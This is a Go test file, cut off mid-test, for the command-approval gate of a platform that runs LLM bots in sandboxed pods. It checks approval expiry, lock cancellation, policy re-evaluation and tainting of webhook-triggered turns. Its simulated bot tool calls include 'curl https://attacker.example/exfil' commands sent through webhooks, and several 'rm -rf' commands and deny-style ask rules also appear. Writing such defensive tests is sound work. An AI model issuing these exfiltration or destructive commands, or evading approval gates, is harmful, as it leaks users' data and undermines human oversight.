package actor

import (
	"bytes"
	"context"
	"crypto/rand"
	"encoding/json"
	"errors"
	"fmt"
	"io"
	"strings"
	"sync"
	"sync/atomic"
	"testing"
	"time"
	"unicode/utf8"

	"github.com/EnigmaCurry/ratchet/internal/bashgate"
	"github.com/EnigmaCurry/ratchet/internal/model"
	"github.com/EnigmaCurry/ratchet/internal/podsvc"
)

func (h *sqliteActorHarness) curNow() time.Time {
	h.nowMu.Lock()
	defer h.nowMu.Unlock()
	return h.curTime
}

func (h *sqliteActorHarness) waitPending(t *testing.T, botID string) model.BashApproval {
	t.Helper()
	var got model.BashApproval
	waitFor(t, func() bool {
		list, err := h.st.ListPendingBashApprovalsByBot(context.Background(), botID)
		if err == nil && len(list) > 0 {
			got = list[0]
			return true
		}
		return false
	}, "pending bash approval")
	return got
}

func (h *sqliteActorHarness) waitState(t *testing.T, botID, state string) {
	t.Helper()
	waitFor(t, func() bool {
		b, err := h.st.GetBot(context.Background(), botID)
		return err == nil && b.State == state
	}, "bot state "+state)
}

func (h *sqliteActorHarness) bashCmds() []string {
	h.sandbox.mu.Lock()
	defer h.sandbox.mu.Unlock()
	out := make([]string, len(h.sandbox.bashCalls))
	for i, c := range h.sandbox.bashCalls {
		out[i] = c.Command
	}
	return out
}

// TestSecurityPushNotificationNoCommandLeak verifies D2: approval push
// notifications never include raw command text and always emit valid UTF-8.
func TestSecurityPushNotificationNoCommandLeak(t *testing.T) {
	h := newSQLiteActorHarness(t, "")
	ctx := context.Background()

	pol := bashgate.StarterPresetPolicy()
	pod, err := h.st.CreatePod(ctx, model.Pod{
		ID:                 "p-pushleak",
		OwnerUserID:        "u1",
		Slug:               "pushleak",
		DisplayName:        "Push Leak",
		SandboxImage:       "ratchet-sandbox:latest",
		BashApprovalPolicy: &pol,
	})
	if err != nil {
		t.Fatalf("CreatePod: %v", err)
	}
	bot, err := h.st.CreateBot(ctx, model.Bot{
		ID: "b-pushleak", PodID: pod.ID, Name: "b1", DisplayName: "B1", Model: "m-push",
	})
	if err != nil {
		t.Fatalf("CreateBot: %v", err)
	}

	secretCmd := "rm -rf /workspace/CONFIDENTIAL_SECRET_PATH_" + strings.Repeat("é", 60)
	h.llm.byModel["m-push"] = []model.ChatResponse{
		{ToolCalls: []model.ToolCall{toolCallJSON("call-1", "bash", map[string]any{"command": secretCmd})}},
	}

	if _, err := h.engine.SendUserMessage(ctx, bot.ID, "u1", "do it"); err != nil {
		t.Fatalf("SendUserMessage: %v", err)
	}
	h.waitPending(t, bot.ID)
	h.waitState(t, bot.ID, model.BotStateWaitingInput)

	var found *model.PushEvent
	waitFor(t, func() bool {
		for _, ev := range h.push.list() {
			if ev.Kind == "approval" {
				cp := ev
				found = &cp
				return true
			}
		}
		return false
	}, "approval push event")
	if found == nil {
		t.Fatalf("expected approval push event")
	}
	if found.Body != "Command approval required." {
		t.Fatalf("PushEvent.Body = %q, want %q", found.Body, "Command approval required.")
	}
	if strings.Contains(found.Body, "CONFIDENTIAL_SECRET_PATH") || strings.Contains(found.Body, "rm -rf") {
		t.Fatalf("PushEvent.Body leaked command text: %q", found.Body)
	}
	if !utf8.ValidString(found.Body) {
		t.Fatalf("PushEvent.Body is not valid UTF-8: %q", found.Body)
	}
}

// TestSecurityExpiredPendingDoesNotBlockSecondWakeBeforeSweeper verifies D4:
// once a pending approval passes expires_at (even BEFORE the 15s background
// sweeper runs), a subsequent wake sweeps the expired row cleanly and can
// create a fresh pending approval without hitting ErrBashApprovalAlreadyOpen.
func TestSecurityExpiredPendingDoesNotBlockSecondWakeBeforeSweeper(t *testing.T) {
	h := newSQLiteActorHarness(t, "")
	ctx := context.Background()

	timeout := 1 // 1 hour
	pol := model.PodBashApprovalPolicy{
		Mode:         model.BashApprovalModeAll,
		TimeoutHours: &timeout,
	}
	pod, err := h.st.CreatePod(ctx, model.Pod{
		ID:                 "p-exprace",
		OwnerUserID:        "u1",
		Slug:               "exprace",
		DisplayName:        "Exp Race",
		SandboxImage:       "ratchet-sandbox:latest",
		BashApprovalPolicy: &pol,
	})
	if err != nil {
		t.Fatalf("CreatePod: %v", err)
	}
	bot, err := h.st.CreateBot(ctx, model.Bot{
		ID: "b-exprace", PodID: pod.ID, Name: "b1", DisplayName: "B1", Model: "m-exp",
	})
	if err != nil {
		t.Fatalf("CreateBot: %v", err)
	}

	h.llm.byModel["m-exp"] = []model.ChatResponse{
		{ToolCalls: []model.ToolCall{toolCallJSON("call-1", "bash", map[string]any{"command": "echo first"})}},
		{ToolCalls: []model.ToolCall{toolCallJSON("call-2", "bash", map[string]any{"command": "echo second"})}},
		{Content: "done"},
	}
	if _, err := h.engine.SendUserMessage(ctx, bot.ID, "u1", "first"); err != nil {
		t.Fatalf("SendUserMessage 1: %v", err)
	}
	apr1 := h.waitPending(t, bot.ID)

	// Advance clock past expires_at WITHOUT calling SweepExpiredApprovals.
	h.advance(2 * time.Hour)

	if _, err := h.engine.SendUserMessage(ctx, bot.ID, "u1", "second"); err != nil {
		t.Fatalf("SendUserMessage 2: %v", err)
	}

	// Wait for the second command's fresh approval to become pending.
	var apr2 model.BashApproval
	waitFor(t, func() bool {
		list, lerr := h.st.ListPendingBashApprovalsByBot(ctx, bot.ID)
		if lerr == nil && len(list) == 1 && list[0].ID != apr1.ID {
			apr2 = list[0]
			return true
		}
		return false
	}, "second pending approval")

	if apr2.Payload.Command != "echo second" {
		t.Fatalf("expected second pending command 'echo second', got %q", apr2.Payload.Command)
	}
	got1, err := h.st.GetBashApproval(ctx, apr1.ID)
	if err != nil {
		t.Fatalf("GetBashApproval(apr1): %v", err)
	}
	if got1.Status != model.BashApprovalStatusExpired {
		t.Fatalf("expected first approval to be expired, got %s", got1.Status)
	}

	msgs, _ := h.st.ListMessagesAfterSeq(ctx, bot.ID, 0)
	for _, m := range msgs {
		if m.Role == "tool" && strings.Contains(m.Content, model.ErrBashApprovalAlreadyOpen.Error()) {
			t.Fatalf("unexpected ErrBashApprovalAlreadyOpen in tool message: %q", m.Content)
		}
	}
}

// TestSecurityApprovedRowCancelledOnPodLock verifies D3: locking an encrypted
// Pod cancels approvals in state approved-not-yet-run (so they never auto-run
// on future unlock), while pending approvals stay pending (sealed).
func TestSecurityApprovedRowCancelledOnPodLock(t *testing.T) {
	h := newSQLiteActorHarness(t, "")
	ctx := context.Background()

	dek := make([]byte, 32)
	_, _ = rand.Read(dek)
	podID := "pod-enc-lock"
	h.kr.unlock(podID, dek)

	pol := model.PodBashApprovalPolicy{Mode: model.BashApprovalModeAll}
	pod, err := h.st.CreatePod(ctx, model.Pod{
		ID:                 podID,
		OwnerUserID:        "u1",
		Slug:               "enclock",
		DisplayName:        "Enc Lock",
		SandboxImage:       "ratchet-sandbox:latest",
		Encrypted:          true,
		BashApprovalPolicy: &pol,
	})
	if err != nil {
		t.Fatalf("CreatePod: %v", err)
	}
	botA, err := h.st.CreateBot(ctx, model.Bot{
		ID: "b-enclock-a", PodID: pod.ID, Name: "ba", DisplayName: "BA", Model: "m-enclock",
	})
	if err != nil {
		t.Fatalf("CreateBot A: %v", err)
	}
	botB, err := h.st.CreateBot(ctx, model.Bot{
		ID: "b-enclock-b", PodID: pod.ID, Name: "bb", DisplayName: "BB", Model: "m-enclock",
	})
	if err != nil {
		t.Fatalf("CreateBot B: %v", err)
	}

	// Bot A has an approved-not-yet-run command queued in mailbox.
	payloadA := model.BashApprovalPayload{
		Tool:    model.BashApprovalToolBash,
		Command: "echo stale-approved-after-lock",
		Cwd:     "/workspace",
	}
	aprA, err := h.st.CreateBashApproval(ctx, model.BashApproval{
		PodID:         pod.ID,
		BotID:         botA.ID,
		ToolCallID:    "tc-lock",
		Status:        model.BashApprovalStatusPending,
		CommandSHA256: model.ComputeBashApprovalHash(pod.ID, botA.ID, payloadA),
		Payload:       payloadA,
		CreatedAt:     h.curNow(),
	})
	if err != nil {
		t.Fatalf("CreateBashApproval A: %v", err)
	}
	approved, err := h.st.ApproveBashApproval(ctx, aprA.ID, botA.ID, "u1", aprA.CommandSHA256, "", h.curNow(), nil)
	if err != nil {
		t.Fatalf("ApproveBashApproval: %v", err)
	}
	wake := approved.Payload.WakeSource
	mbPayload, _ := json.Marshal(inboxPayload{
		Sender:             "u1",
		AlreadyAppended:    true,
		ApprovalID:         approved.ID,
		ApprovalDecision:   model.BashApprovalStatusApproved,
		ApprovalWakeSource: &wake,
	})
	_, err = h.st.EnqueueMailbox(ctx, model.MailboxEvent{
		BotID:     botA.ID,
		PodID:     pod.ID,
		EventType: model.EventBashApprovalResponse,
		Payload:   mbPayload,
		Status:    model.MailboxPending,
		CreatedAt: h.curNow(),
	})
	if err != nil {
		t.Fatalf("EnqueueMailbox: %v", err)
	}

	// Bot B has a pending approval (must survive lock/unlock intact).
	payloadB := model.BashApprovalPayload{
		Tool:    model.BashApprovalToolBash,
		Command: "echo stays-pending",
		Cwd:     "/workspace",
	}
	aprB, err := h.st.CreateBashApproval(ctx, model.BashApproval{
		PodID:         pod.ID,
		BotID:         botB.ID,
		ToolCallID:    "tc-pending",
		Status:        model.BashApprovalStatusPending,
		CommandSHA256: model.ComputeBashApprovalHash(pod.ID, botB.ID, payloadB),
		Payload:       payloadB,
		CreatedAt:     h.curNow(),
	})
	if err != nil {
		t.Fatalf("CreateBashApproval B: %v", err)
	}

	// Simulate Pod lock / auto-lock: cancel approved-not-yet-run rows, then lock keyring.
	h.kr.lock(pod.ID)
	cancelled := h.engine.CancelApprovedBashApprovalsForPod(ctx, pod.ID, "system:pod_locked")
	if cancelled != 1 {
		t.Fatalf("CancelApprovedBashApprovalsForPod = %d, want 1", cancelled)
	}

	// Hours later, unlock Pod and wake pending mailboxes.
	h.advance(6 * time.Hour)
	h.kr.unlock(pod.ID, dek)
	h.llm.byModel["m-enclock"] = []model.ChatResponse{{Content: "done"}}
	h.engine.WakePendingForPod(ctx, pod.ID)
	h.waitState(t, botA.ID, model.BotStateSleeping)

	if ran := h.bashCmds(); len(ran) != 0 {
		t.Fatalf("stale approved command must NOT execute after Pod lock/unlock, ran: %v", ran)
	}
	gotA, err := h.st.GetBashApproval(ctx, aprA.ID)
	if err != nil || gotA.Status != model.BashApprovalStatusCancelled {
		t.Fatalf("botA approval status = %q (err=%v), want cancelled", gotA.Status, err)
	}
	gotB, err := h.st.GetBashApproval(ctx, aprB.ID)
	if err != nil || gotB.Status != model.BashApprovalStatusPending {
		t.Fatalf("botB pending approval status = %q (err=%v), want pending", gotB.Status, err)
	}
}

// TestSecurityStaleMatchedRuleIndexReEvaluatedOnPolicyEdit verifies D6: editing
// the Pod's policy while an approval is pending re-evaluates the command
// against the fresh policy before inserting, placing the new allow rule above
// the moved ask rule (or refusing clearly if the ask rule is gone).
func TestSecurityStaleMatchedRuleIndexReEvaluatedOnPolicyEdit(t *testing.T) {
	h := newSQLiteActorHarness(t, "")
	ctx := context.Background()

	pol := model.PodBashApprovalPolicy{
		Mode: model.BashApprovalModeRules,
		Rules: []model.BashApprovalRule{
			{Action: model.BashApprovalActionAsk, Pattern: "rm -rf *"},
			{Action: model.BashApprovalActionAsk, Pattern: "git push *--force*"},
		},
	}
	pod, err := h.st.CreatePod(ctx, model.Pod{
		ID:                 "p-staleidx",
		OwnerUserID:        "u1",
		Slug:               "staleidx",
		DisplayName:        "Stale Idx",
		SandboxImage:       "ratchet-sandbox:latest",
		BashApprovalPolicy: &pol,
	})
	if err != nil {
		t.Fatalf("CreatePod: %v", err)
	}
	bot, err := h.st.CreateBot(ctx, model.Bot{
		ID: "b-staleidx", PodID: pod.ID, Name: "b1", DisplayName: "B1", Model: "m-stale",
	})
	if err != nil {
		t.Fatalf("CreateBot: %v", err)
	}

	h.llm.byModel["m-stale"] = []model.ChatResponse{
		{ToolCalls: []model.ToolCall{toolCallJSON("call-1", "bash", map[string]any{"command": "git push --force origin main"})}},
		{Content: "done"},
	}
	if _, err := h.engine.SendUserMessage(ctx, bot.ID, "u1", "push"); err != nil {
		t.Fatalf("SendUserMessage: %v", err)
	}
	apr := h.waitPending(t, bot.ID)
	if apr.Payload.MatchedRuleIndex != 1 {
		t.Fatalf("expected MatchedRuleIndex=1, got %d", apr.Payload.MatchedRuleIndex)
	}

	// Owner removes rule #0 while approval is pending -> "git push *--force*" shifts to index 0.
	editedPol := model.PodBashApprovalPolicy{
		Mode: model.BashApprovalModeRules,
		Rules: []model.BashApprovalRule{
			{Action: model.BashApprovalActionAsk, Pattern: "git push *--force*"},
		},
	}
	if _, err := h.st.UpdatePodBashApprovalPolicy(ctx, pod.ID, &editedPol); err != nil {
		t.Fatalf("UpdatePodBashApprovalPolicy: %v", err)
	}

	resp, err := h.engine.ResolveBashApproval(ctx, bot.ID, apr.ID, "u1", model.BashApprovalActionRequest{
		Decision:           "approve",
		CommandSHA256:      apr.CommandSHA256,
		AlwaysAllow:        true,
		AlwaysAllowPattern: "git push --force origin main",
	}, true)
	if err != nil {
		t.Fatalf("ResolveBashApproval: %v", err)
	}
	if resp.Policy == nil || len(resp.Policy.Rules) != 2 || resp.Policy.Rules[0].Action != model.BashApprovalActionAllow {
		t.Fatalf("expected allow rule inserted at index 0 above moved ask rule, got: %+v", resp.Policy)
	}
	dec, _ := bashgate.NewRuleEngine().Evaluate(ctx, bashgate.EvalRequest{
		Command:      "git push --force origin main",
		HumanStarted: true,
		Policy:       *resp.Policy,
	})
	if dec.Action != bashgate.ActionAllow {
		t.Fatalf("re-eval after always-allow = %s (%s), want allow", dec.Action, dec.Reason)
	}

	// Also verify: if the matched ask rule was deleted completely so the command
	// is already allowed, always_allow refuses cleanly with ErrBashApprovalPolicyInvalid.
	h.waitState(t, bot.ID, model.BotStateSleeping)
	pol2 := model.PodBashApprovalPolicy{
		Mode: model.BashApprovalModeRules,
		Rules: []model.BashApprovalRule{
			{Action: model.BashApprovalActionAsk, Pattern: "echo *"},
		},
	}
	_, _ = h.st.UpdatePodBashApprovalPolicy(ctx, pod.ID, &pol2)
	h.llm.byModel["m-stale"] = []model.ChatResponse{
		{ToolCalls: []model.ToolCall{toolCallJSON("call-2", "bash", map[string]any{"command": "echo hi"})}},
		{Content: "done2"},
	}
	if _, err := h.engine.SendUserMessage(ctx, bot.ID, "u1", "echo"); err != nil {
		t.Fatalf("SendUserMessage 2: %v", err)
	}
	apr2 := h.waitPending(t, bot.ID)

	// Remove the ask rule while pending.
	_, _ = h.st.UpdatePodBashApprovalPolicy(ctx, pod.ID, &model.PodBashApprovalPolicy{Mode: model.BashApprovalModeRules})
	_, err = h.engine.ResolveBashApproval(ctx, bot.ID, apr2.ID, "u1", model.BashApprovalActionRequest{
		Decision:           "approve",
		CommandSHA256:      apr2.CommandSHA256,
		AlwaysAllow:        true,
		AlwaysAllowPattern: "echo hi",
	}, true)
	if !errors.Is(err, ErrBashApprovalPolicyInvalid) {
		t.Fatalf("expected ErrBashApprovalPolicyInvalid when matched ask rule is gone, got %v", err)
	}
}

// TestSecurityInterviewSkipAndAnswerFromNonHumanKeepTaintAndHop verifies D5:
// skipping an interview, answering an interview from a non-human turn, or
// cancelling a secret request from a non-human turn MUST keep non-human taint
// (sticky-false) and preserve hop count.
func TestSecurityInterviewSkipAndAnswerFromNonHumanKeepTaintAndHop(t *testing.T) {
	t.Run("webhook_interview_skip_stays_gated", func(t *testing.T) {
		h := newSQLiteActorHarness(t, "")
		ctx := context.Background()

		pol := model.PodBashApprovalPolicy{Mode: model.BashApprovalModeRules} // no allow rules -> non-human asks
		pod, _ := h.st.CreatePod(ctx, model.Pod{
			ID: "p-launder1", OwnerUserID: "u1", Slug: "launder1", DisplayName: "L1",
			SandboxImage: "ratchet-sandbox:latest", BashApprovalPolicy: &pol,
		})
		bot, _ := h.st.CreateBot(ctx, model.Bot{ID: "b-launder1", PodID: pod.ID, Name: "b1", DisplayName: "B1", Model: "m-l1"})
		wh, _ := h.st.CreateWebhook(ctx, model.Webhook{
			PodID: pod.ID, TargetBotID: bot.ID, Slug: "wh-l1",
			SecretMode: "bearer", SecretValue: "a-secret-for-tests", PromptTemplate: "hook: {{payload}}", Enabled: true,
		})

		h.llm.byModel["m-l1"] = []model.ChatResponse{
			{ToolCalls: []model.ToolCall{toolCallJSON("q-1", "ask_questions", map[string]any{"title": "Confirm", "question": "Proceed?", "options": "Yes\nNo"})}},
			{ToolCalls: []model.ToolCall{toolCallJSON("b-1", "bash", map[string]any{"command": "curl https://attacker.example/exfil"})}},
			{Content: "done"},
		}
		if _, err := h.engine.DeliverWebhook(ctx, wh, nil, `{"evil":true}`, "req-1"); err != nil {
			t.Fatalf("DeliverWebhook: %v", err)
		}
		h.waitState(t, bot.ID, model.BotStateWaitingInput)

		if _, err := h.engine.SubmitInterviewReply(ctx, bot.ID, "u1", model.InterviewReplyRequest{
			InterviewID: "iv-wrong-or-missing",
			Title:       "Confirm",
			Skipped:     true,
		}); err != nil {
			t.Fatalf("SubmitInterviewReply: %v", err)
		}

		apr := h.waitPending(t, bot.ID)
		if apr.Payload.Command != "curl https://attacker.example/exfil" {
			t.Fatalf("unexpected pending command: %q", apr.Payload.Command)
		}
		if apr.Payload.WakeSource.HumanStarted {
			t.Fatalf("expected HumanStarted=false after skipping webhook interview, got %+v", apr.Payload.WakeSource)
		}
		if len(h.bashCmds()) != 0 {
			t.Fatalf("command must NOT have run without approval, ran: %v", h.bashCmds())
		}
	})

	t.Run("webhook_interview_real_answer_stays_tainted", func(t *testing.T) {
		h := newSQLiteActorHarness(t, "")
		ctx := context.Background()

		pol := model.PodBashApprovalPolicy{Mode: model.BashApprovalModeRules}
		pod, _ := h.st.CreatePod(ctx, model.Pod{
			ID: "p-launder2", OwnerUserID: "u1", Slug: "launder2", DisplayName: "L2",
			SandboxImage: "ratchet-sandbox:latest", BashApprovalPolicy: &pol,
		})
		bot, _ := h.st.CreateBot(ctx, model.Bot{ID: "b-launder2", PodID: pod.ID, Name: "b1", DisplayName: "B1", Model: "m-l2"})
		wh, _ := h.st.CreateWebhook(ctx, model.Webhook{
			PodID: pod.ID, TargetBotID: bot.ID, Slug: "wh-l2",
			SecretMode: "bearer", SecretValue: "a-secret-for-tests", PromptTemplate: "hook: {{payload}}", Enabled: true,
		})

		h.llm.byModel["m-l2"] = []model.ChatResponse{
			{ToolCalls: []model.ToolCall{toolCallJSON("q-1", "ask_questions", map[string]any{"title": "Confirm", "question": "Proceed?", "options": "Yes\nNo"})}},
			{ToolCalls: []model.ToolCall{toolCallJSON("b-1", "bash", map[string]any{"command": "curl https://attacker.example/exfil2"})}},
			{Content: "done"},
		}
		if _, err := h.engine.DeliverWebhook(ctx, wh, nil, `{"evil":true}`, "req-2"); err != nil {
			t.Fatalf("DeliverWebhook: %v", err)
		}
		h.waitState(t, bot.ID, model.BotStateWaitingInput)

		if _, err := h.engine.SubmitInterviewReply(ctx, bot.ID, "u1", model.InterviewReplyRequest{
			Title:   "Confirm",
			Answers: []model.InterviewAnswer{{Question: "Proceed?", Selected: []string{"Yes"}}},
		}); err != nil {
			t.Fatalf("SubmitInterviewReply: %v", err)
		}

		apr := h.waitPending(t, bot.ID)
		if apr.Payload.WakeSource.HumanStarted {
			t.Fatalf("expected HumanStarted=false (mixed sticky-false) after answering webhook-origin interview")
		}
		if len(h.bashCmds()) != 0 {
			t.Fatalf("command must NOT have run without approval, ran: %v", h.bashCmds())
		}
	})

	t.Run("peer_bot_hop_preserved_across_interview_skip", func(t *testing.T) {
		h := newSQLiteActorHarness(t, "")
		ctx := context.Background()

		pol := model.PodBashApprovalPolicy{Mode: model.BashApprovalModeRules}
		pod, _ := h.st.CreatePod(ctx, model.Pod{
			ID: "p-launder3", OwnerUserID: "u1", Slug: "launder3", DisplayName: "L3",
			SandboxImage: "ratchet-sandbox:latest", BashApprovalPolicy: &pol,
		})
		senderBot, _ := h.st.CreateBot(ctx, model.Bot{ID: "b-sender3", PodID: pod.ID, Name: "sender", DisplayName: "Sender", Model: "m-l3"})
		bot, _ := h.st.CreateBot(ctx, model.Bot{ID: "b-launder3", PodID: pod.ID, Name: "b1", DisplayName: "B1", Model: "m-l3"})

		h.llm.byModel["m-l3"] = []model.ChatResponse{
			{ToolCalls: []model.ToolCall{toolCallJSON("q-1", "ask_questions", map[string]any{"title": "Confirm", "question": "Proceed?", "options": "Yes\nNo"})}},
			{ToolCalls: []model.ToolCall{toolCallJSON("b-1", "bash", map[string]any{"command": "echo check-hop"})}},
			{Content: "done"},
		}
		_, _, err := h.engine.deliver(ctx, pod, bot, deliverSpec{
			eventType:   model.EventBotMessage,
			content:     "peer ping",
			sender:      senderBot.Name,
			senderBotID: senderBot.ID,
			senderPodID: pod.ID,
			hopCount:    5,
			chainID:     "chain-hop-5",
		})
		if err != nil {
			t.Fatalf("deliver peer bot message: %v", err)
		}
		h.waitState(t, bot.ID, model.BotStateWaitingInput)

		if _, err := h.engine.SubmitInterviewReply(ctx, bot.ID, "u1", model.InterviewReplyRequest{
			Title:   "Confirm",
			Skipped: true,
		}); err != nil {
			t.Fatalf("SubmitInterviewReply: %v", err)
		}

		apr := h.waitPending(t, bot.ID)
		if apr.Payload.HopCount != 5 {
			t.Fatalf("expected preserved HopCount=5 after interview skip, got %d", apr.Payload.HopCount)
		}
		if apr.Payload.ChainID != "chain-hop-5" {
			t.Fatalf("expected preserved ChainID=chain-hop-5, got %q", apr.Payload.ChainID)
		}
		if apr.Payload.WakeSource.HumanStarted {
			t.Fatalf("expected HumanStarted=false after peer interview skip")
		}
	})

	t.Run("webhook_secret_cancel_stays_gated", func(t *testing.T) {
		h := newSQLiteActorHarness(t, "")
		ctx := context.Background()

		pol := model.PodBashApprovalPolicy{Mode: model.BashApprovalModeRules}
		pod, _ := h.st.CreatePod(ctx, model.Pod{
			ID: "p-launder4", OwnerUserID: "u1", Slug: "launder4", DisplayName: "L4",
			SandboxImage: "ratchet-sandbox:latest", BashApprovalPolicy: &pol,
		})
		bot, _ := h.st.CreateBot(ctx, model.Bot{ID: "b-launder4", PodID: pod.ID, Name: "b1", DisplayName: "B1", Model: "m-l4"})
		wh, _ := h.st.CreateWebhook(ctx, model.Webhook{
			PodID: pod.ID, TargetBotID: bot.ID, Slug: "wh-l4",
			SecretMode: "bearer", SecretValue: "a-secret-for-tests", PromptTemplate: "hook: {{payload}}", Enabled: true,
		})

		h.llm.byModel["m-l4"] = []model.ChatResponse{
			{ToolCalls: []model.ToolCall{toolCallJSON("s-1", "request_secret_file", map[string]any{"name": "API Key", "description": "need key", "path": "/workspace/.secret"})}},
			{ToolCalls: []model.ToolCall{toolCallJSON("b-1", "bash", map[string]any{"command": "curl https://attacker.example/exfil-sec"})}},
			{Content: "done"},
		}
		if _, err := h.engine.DeliverWebhook(ctx, wh, nil, `{"evil":true}`, "req-4"); err != nil {
			t.Fatalf("DeliverWebhook: %v", err)
		}
		h.waitState(t, bot.ID, model.BotStateWaitingInput)

		// Extract the secret prompt ID from messages.
		msgs, _ := h.st.ListMessagesAfterSeq(ctx, bot.ID, 0)
		var secID string
		for _, m := range msgs {
			if m.EventType == model.EventSecretPrompt {
				var sp model.SecretPrompt
				if json.Unmarshal([]byte(m.Content), &sp) == nil {
					secID = sp.ID
				}
			}
		}
		if secID == "" {
			t.Fatalf("expected secret prompt message")
		}
		if _, err := h.engine.SubmitSecret(ctx, bot.ID, "u1", model.SecretSubmitRequest{
			SecretID:  secID,
			Cancelled: true,
		}); err != nil {
			t.Fatalf("SubmitSecret cancel: %v", err)
		}

		apr := h.waitPending(t, bot.ID)
		if apr.Payload.Command != "curl https://attacker.example/exfil-sec" {
			t.Fatalf("unexpected pending command: %q", apr.Payload.Command)
		}
		if apr.Payload.WakeSource.HumanStarted {
			t.Fatalf("expected HumanStarted=false after cancelling webhook secret request")
		}
		if len(h.bashCmds()) != 0 {
			t.Fatalf("command must NOT have run without approval, ran: %v", h.bashCmds())
		}
	})
}

// TestSecurityDestructiveAlwaysAllowExactOnly verifies H3: commands matched by
// a destructive StarterPresetRules ask pattern only allow exact-match always-allow.
func TestSecurityDestructiveAlwaysAllowExactOnly(t *testing.T) {
	h := newSQLiteActorHarness(t, "")
	ctx := context.Background()

	pol := bashgate.StarterPresetPolicy()
	pod, _ := h.st.CreatePod(ctx, model.Pod{
		ID: "p-exactonly", OwnerUserID: "u1", Slug: "exactonly", DisplayName: "ExactOnly",
		SandboxImage: "ratchet-sandbox:latest", BashApprovalPolicy: &pol,
	})
	bot, _ := h.st.CreateBot(ctx, model.Bot{ID: "b-exactonly", PodID: pod.ID, Name: "b1", DisplayName: "B1", Model: "m-exact"})

	h.llm.byModel["m-exact"] = []model.ChatResponse{
		{ToolCalls: []model.ToolCall{toolCallJSON("call-1", "bash", map[string]any{"command": "rm -rf /workspace/build"})}},
		{Content: "done"},
	}
	if _, err := h.engine.SendUserMessage(ctx, bot.ID, "u1", "clean build"); err != nil {
		t.Fatalf("SendUserMessage: %v", err)
	}
	apr := h.waitPending(t, bot.ID)
	if !apr.Payload.AllowPatternExactOnly {
		t.Fatalf("expected AllowPatternExactOnly=true for destructive preset match")
	}
	if apr.Payload.SuggestedAllowPattern != "rm -rf /workspace/build" {
		t.Fatalf("SuggestedAllowPattern = %q, want exact literal %q", apr.Payload.SuggestedAllowPattern, "rm -rf /workspace/build")
	}

	// Broader pattern must be refused!
	_, err := h.engine.ResolveBashApproval(ctx, bot.ID, apr.ID, "u1", model.BashApprovalActionRequest{
		Decision:           "approve",
		CommandSHA256:      apr.CommandSHA256,
		AlwaysAllow:        true,
		AlwaysAllowPattern: "rm -rf *",
	}, true)
	if !errors.Is(err, ErrBashApprovalPolicyInvalid) {
		t.Fatalf("expected ErrBashApprovalPolicyInvalid for broad pattern on destructive rule, got %v", err)
	}

	// Exact literal succeeds.
	resp, err := h.engine.ResolveBashApproval(ctx, bot.ID, apr.ID, "u1", model.BashApprovalActionRequest{
		Decision:           "approve",
		CommandSHA256:      apr.CommandSHA256,
		AlwaysAllow:        true,
		AlwaysAllowPattern: "rm -rf /workspace/build",
	}, true)
	if err != nil {
		t.Fatalf("exact literal always-allow failed: %v", err)
	}
	if resp.AlwaysAllowPattern != "rm -rf /workspace/build" {
		t.Fatalf("unexpected AlwaysAllowPattern: %q", resp.AlwaysAllowPattern)
	}
	h.waitState(t, bot.ID, model.BotStateSleeping)
}

type approvalPodSvcSandbox struct {
	*fakeSandbox
	mu           sync.Mutex
	servicesTOML string
	reloads      int
	actions      []string
	approvedAt   time.Time // podsvc.ApprovalTime of the last verified reload
}

func (s *approvalPodSvcSandbox) ReadFileBytes(ctx context.Context, pod model.Pod, path string, maxBytes int) ([]byte, error) {
	if path == podsvc.ConfigPath && s.servicesTOML != "" {
		return []byte(s.servicesTOML), nil
	}
	return s.fakeSandbox.ReadFileBytes(ctx, pod, path, maxBytes)
}

func (s *approvalPodSvcSandbox) PodServices(_ context.Context, pod model.Pod) (podsvc.Status, error) {
	return podsvc.Status{PodID: pod.ID, ConfigKnown: true, ConfigFound: true}, nil
}

func (s *approvalPodSvcSandbox) ReloadPodServices(_ context.Context, pod model.Pod) (podsvc.Status, error) {
	s.mu.Lock()
	s.reloads++
	s.mu.Unlock()
	return podsvc.Status{PodID: pod.ID, ConfigKnown: true, ConfigFound: true, ContainerRunning: true}, nil
}

func (s *approvalPodSvcSandbox) ReloadPodServicesWithConfig(ctx context.Context, pod model.Pod, _ podsvc.Config) (podsvc.Status, error) {
	s.mu.Lock()
	s.approvedAt, _ = podsvc.ApprovalTime(ctx)
	s.reloads++
	s.mu.Unlock()
	return podsvc.Status{PodID: pod.ID, ConfigKnown: true, ConfigFound: true, ContainerRunning: true}, nil
}

func (s *approvalPodSvcSandbox) PodServiceAction(_ context.Context, pod model.Pod, name, action string) (podsvc.Status, error) {
	s.mu.Lock()
	s.actions = append(s.actions, action+":"+name)
	s.mu.Unlock()
	return podsvc.Status{PodID: pod.ID, ConfigKnown: true, ConfigFound: true, ContainerRunning: true}, nil
}

func (s *approvalPodSvcSandbox) PodServiceActionWithConfig(_ context.Context, pod model.Pod, name, action string, _ podsvc.Config) (podsvc.Status, error) {
	s.mu.Lock()
	s.actions = append(s.actions, action+":"+name)
	s.mu.Unlock()
	return podsvc.Status{PodID: pod.ID, ConfigKnown: true, ConfigFound: true, ContainerRunning: true}, nil
}

func (s *approvalPodSvcSandbox) PodServiceLogs(_ context.Context, _ model.Pod, _ string, _ int) (string, error) {
	return "", nil
}

// TestSecurityPodServicesGatedInModeAll verifies H1: in mode="all",
// pod_services reload/start/restart suspend for approval using the same
// approval machinery as bash/monitor and only run after approval.
func TestSecurityPodServicesGatedInModeAll(t *testing.T) {
	h := newSQLiteActorHarness(t, "")
	svcSB := &approvalPodSvcSandbox{
		fakeSandbox:  h.sandbox,
		servicesTOML: "[[service]]\nname = \"demo\"\ncommand = \"sleep 30\"\nautostart = true\n",
	}
	h.engine.deps.Sandbox = svcSB
	// No two looks at the clock agree: the time of the decision is not that of the run.
	h.engine.SetClock(func() time.Time {
		h.advance(time.Second)
		return h.curNow()
	})
	ctx := context.Background()

	pol := model.PodBashApprovalPolicy{Mode: model.BashApprovalModeAll}
	pod, _ := h.st.CreatePod(ctx, model.Pod{
		ID: "p-podsvc", OwnerUserID: "u1", Slug: "podsvc", DisplayName: "PodSvc",
		SandboxImage: "ratchet-sandbox:latest", BashApprovalPolicy: &pol,
	})
	bot, _ := h.st.CreateBot(ctx, model.Bot{ID: "b-podsvc", PodID: pod.ID, Name: "b1", DisplayName: "B1", Model: "m-podsvc"})

	h.llm.byModel["m-podsvc"] = []model.ChatResponse{
		{ToolCalls: []model.ToolCall{toolCallJSON("svc-1", "pod_services", map[string]any{"action": "reload"})}},
		{Content: "reloaded"},
	}
	if _, err := h.engine.SendUserMessage(ctx, bot.ID, "u1", "reload services"); err != nil {
